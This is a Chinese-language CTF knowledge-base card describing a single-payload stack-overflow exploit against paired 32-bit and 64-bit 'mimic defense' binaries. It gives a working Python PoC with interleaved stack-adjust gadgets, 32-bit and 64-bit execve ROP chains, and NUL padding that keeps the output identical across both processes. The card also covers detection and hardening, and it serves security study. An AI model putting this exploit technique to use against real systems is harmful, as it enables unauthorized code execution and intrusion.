---
id: ctf-pwn-mimic-dual-arch-single-payload-stack-overflow-rop
title: 拟态防御 32/64 双进程同 payload 栈溢出：溢出偏移差 8 字节（0x110/0x118），32 位 add esp,0xc;ret 跳过 64 位返回槽、64 位 add rsp,0xd8;ret 跳过 32 位 ropchain，\x00 填充让 puts 输出一致
type: scenario
domain: ctf
path: ctf/pwn
technique: mimic-dual-arch-single-payload-stack-overflow-rop
tags:
- ctf
- pwn
- stack-overflow
- rop
- mimic-defense
- dual-arch
- x86
- x64
- payload-layout
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1304
  verified_at: '2026-12-15T12:17:56+08:00'
  notes: 已对照原文（含全部 6 张图）核对：32 位 0x110/64 位 0x118 偏移、0x080a8f69 add esp,0xc;ret 与 0x4079d4 add rsp,0xd8;ret、payload 错位布局 (0x110+4+0xc=0x120；0x120+0xd8=0x1f8)、\x00 截断使 puts 输出一致、ROPGadget 默认 11 次 inc eax 缩短为 pop eax+0xb 均与原文/截图一致；原文 exp 为 Python2，卡内已等价整理。无比赛名入卡、无 sources 字段、domain=ctf 与 path=ctf/pwn 一致；非组件类，无受影响版本。
url: /docs/ctf/pwn/ctf-pwn-mimic-dual-arch-single-payload-stack-overflow-rop/
draft: false
kb_aliases:
- 拟态防御 pwn
- mimic pwn 同一 payload
- 32/64 双二进制 同 payload getshell
- 双架构栈溢出 payload 错位
- 双子进程输出一致校验
- add esp 跳过返回槽
---

## 一句话结论

拟态防御 pwn 题会同时跑 32 位和 64 位两个二进制进程，同一份输入各送一份，两边输出一致且都正常退出才通过检查——要 getshell 就得用一条 payload 同时打穿两套架构。当两个二进制的栈溢出偏移恰好差 8 字节（原文 32 位 0x110、64 位 0x118）时，把错位区当"岔路口"：32 位在 0x110 处 ret 进 `add esp,0xc; ret` 跳过 64 位返回槽落到 32 位 ROP 链；64 位在 0x118 处 ret 进 `add rsp,0xd8; ret` 跳过整段 32 位 ROP 链落到 64 位 ROP 链；开头用 `\x00` 截断填充，保证两进程 `puts` 输出一致（都是 "kira"）。

## 原理

- **拟态检查机制**：服务同时启动 32 位与 64 位（异构）两个程序，同一输入各送一份；校验两边输出一致且都未异常退出，否则判 `check down` 直接断开连接。所以要做的是构造一条 payload，输入到 32 位和 64 位程序时输出流完全一致，且两边都能 getshell。
- **8 字节错位的"分叉点"**：两份二进制漏洞同为一个简单栈溢出（原文伪代码：`read(0, &v1, 0x300); return puts(&v1);`）。32 位 `_stkof` 缓冲区在 `[ebp-0x10C]` → 溢出到返回地址 0x110 字节；64 位 `__stkof` 在 `[rbp-0x110]` → 0x118 字节。同一份 payload 在 32 位里 offset 0x110 是返回地址，在 64 位里 offset 0x118 才是返回地址——两个 return 槽错开 8 字节。
- **两条调栈 gadget 交叉跳过**：
  - 32 位在 0x110 放 `add esp, 0xc; ret`（原文 0x080a8f69）：函数 ret 吃掉 0x110 处的地址后 esp=0x114，`add esp, 0xc` → 0x120，正好越过 0x118 开始的 64 位返回槽（8 字节 `add rsp` 地址 + 4 字节），再 ret 落在 0x120 的 32 位 ROP 链首。
  - 64 位在 0x118 放 `add rsp, 0xd8; ret`（原文 0x00000000004079d4）：ret 吃掉 0x118 处地址后 rsp=0x120，`add rsp, 0xd8` → 0x1f8，正好越过 ljust 到 0xd8 的 32 位 ROP 链，落在 0x1f8 的 64 位 ROP 链首。
  - 布局：`'kira'.ljust(0x110,'\x00') + p64(add_esp) + p64(add_rsp) + rop32.ljust(0xd8,'\x00') + rop64`（两条链错位共存）。
- **输出一致靠 `\x00` 截断**：溢出返回后函数还会 `puts(&v1)`。payload 以 `'kira'` 开头、其余填充全是 `\x00`，puts 遇 NUL 即停，32/64 两进程都只输出 "kira"，校验通过。注意 payload 总长要 < read 的 0x300（原文 ROPgadget 默认生成的 32 位链用 11 次 `inc eax; ret` 太长，改成 `pop eax; 0xb; int 0x80` 缩短）。
- **静态、无 PIE 让两套链都固定地址**：32 位 i386（No PIE 0x8048000）与 64 位 amd64（No PIE 0x400000）都是静态编译、Partial RELRO、Canary、NX；32 位走 ret2syscall（`int 0x80` execve），64 位走 `syscall` execve。

## 触发条件

- 服务为"拟态"设计：同输入送 32 位与 64 位两个二进制进程，输出不一致或任一异常退出即 check down。
- 两个二进制同为栈溢出，且溢出偏移差正好能错位放下两条跳栈 gadget（本例差 8 字节：0x110 vs 0x118）。
- 能在各自二进制里找到调整栈指针的 gadget（`add esp, X; ret` / `add rsp, X; ret`），且 X 与错位布局匹配。
- 二进制静态/无 PIE（或已知基址），可以直接把 gadget / ropchain 地址写进 payload。
- 溢出后还有输出函数（如 puts）——需要 `\x00` 截断保证两进程输出一致。

## 利用步骤

1. 检查两份二进制保护与架构：`_stkof` i386 / `__stkof` amd64，均静态、No PIE、NX、Canary。
2. 定位栈溢出并算偏移：`read(0, &v1, 0x300)` + `puts(&v1)`；32 位 0x110、64 位 0x118，差 8 字节。
3. ROPgadget 找调栈 gadget（原文 `ROPgadget --binary <bin> --only "add|ret"`）：32 位 `add esp, 0xc; ret`（0x080a8f69），64 位 `add rsp, 0xd8; ret`（0x4079d4）。
4. 分别生成 32 位 ret2syscall execve 链与 64 位 syscall execve 链；手工截短保证总 payload < 0x300。
5. 拼 payload（开头 'kira' + \x00 填充，中间两条错位 gadget，后面 rop32.ljust(0xd8) 与 rop64），发送后 interactive 得 shell。

## PoC

```python
from struct import pack
p32 = lambda x: pack('<I', x)
p64 = lambda x: pack('<Q', x)

# 32-bit ropchain（ret2syscall execve("/bin//sh")，int 0x80）
rop32  = p32(0x0806e9cb) + p32(0x080d9060) + p32(0x080a8af6) + b'/bin' + p32(0x08056a85)
rop32 += p32(0x0806e9cb) + p32(0x080d9064) + p32(0x080a8af6) + b'//sh' + p32(0x08056a85)
rop32 += p32(0x0806e9cb) + p32(0x080d9068) + p32(0x08056040) + p32(0x08056a85)
rop32 += p32(0x080481c9) + p32(0x080d9060)
rop32 += p32(0x0806e9f2) + p32(0x080d9068) + p32(0x080d9060)
rop32 += p32(0x0806e9cb) + p32(0x080d9068) + p32(0x08056040)
rop32 += p32(0x080a8af6) + p32(0xb) + p32(0x080495a3)   # pop eax; 11; int 0x80

# 64-bit ropchain（syscall execve("/bin//sh")）
rop64  = p64(0x405895) + p64(0x6a10e0) + p64(0x43b97c) + b'/bin//sh' + p64(0x46aea1)
rop64 += p64(0x405895) + p64(0x6a10e8) + p64(0x436ed0) + p64(0x46aea1)
rop64 += p64(0x4005f6) + p64(0x6a10e0) + p64(0x405895) + p64(0x6a10e8)
rop64 += p64(0x43b9d5) + p64(0x6a10e8) + p64(0x436ed0)
rop64 += p64(0x43b97c) + p64(0x3b) + p64(0x461645)      # pop rax; 59; syscall

add_esp = 0x080a8f69   # 32bit: add esp, 0xc ; ret
add_rsp = 0x004079d4   # 64bit: add rsp, 0xd8 ; ret

payload  = b'kira'.ljust(0x110, b'\x00') + p64(add_esp) + p64(add_rsp)
payload += rop32.ljust(0xd8, b'\x00') + rop64
# sendlineafter(b'try to pwn it?\n', payload); interactive()
```

说明：原文 exp 为 Python2 写法（字符串直接拼接），上面为等价整理（bytes 形式）；地址均为原文静态二进制里的固定值（无 PIE）。32 位链注释略去中间 gadget 语义，见原文逐行注释（pop edx/eax/ebx/ecx 等）。

## 变体与关联

- 变体：错位不一定是 8 字节——只要偏移差能让两边各放一条调栈 gadget 交叉跳过对方返回槽/链即可，`add esp/add rsp` 的立即数按布局算。
- 变体：不靠调栈也可让一方的链充当另一方的数据（如把对方的链塞进不执行到的缓冲/常量区），本质都是"同一串字节、两套解析"。
- 关联：另一种 32/64 双二进制拟态题（堆题，off-by-null → unlink → ret2dlresolve 盲注）见 `ctf-pwn-mimic-note-offbynull-unlink-bss-rop-ret2dlresolve-blind-brute`；32 位 ret2syscall 基础见 `binary-pwn-stack-ret2syscall-32bit`；`add rsp,X; ret` 抬高栈顶跳过受限区的同思路见 `binary-pwn-rop-rsp-adjust-gadget-skip-null-constrained-overflow-region`。
- 关联（Web 侧拟态）：多后端（Python/PHP/Node）同表达式一致性裁决的盲注见 `ctf-web-multi-backend-polyglot-bigint-comment-blind-oracle`、`ctf-web-python-eval-chr-concat-time-blind-whitelist`。
- 边界：PIE + ASLR 打开时固定地址链失效；溢出偏移相同（无错位）或差太小放不下跳栈 gadget 时该法不成立。

## 检测与防御

- **出题/拟态校验侧**：只比"输出一致"不够，应同时约束行为（耗时、交互次数），并对进程独立随机化布局；否则"同输入同输出"反而成了可利用的漏洞面。
- **通用加固**：PIE + ASLR（链地址不可固定）、全 RELRO、正确的栈保护与长度检查。
- **检测**：输入超长、包含大量 `\x00` 与密集地址（32/64 混排指针）的请求可作为可疑特征；同一连接短时间输入多次超长数据也应关注。
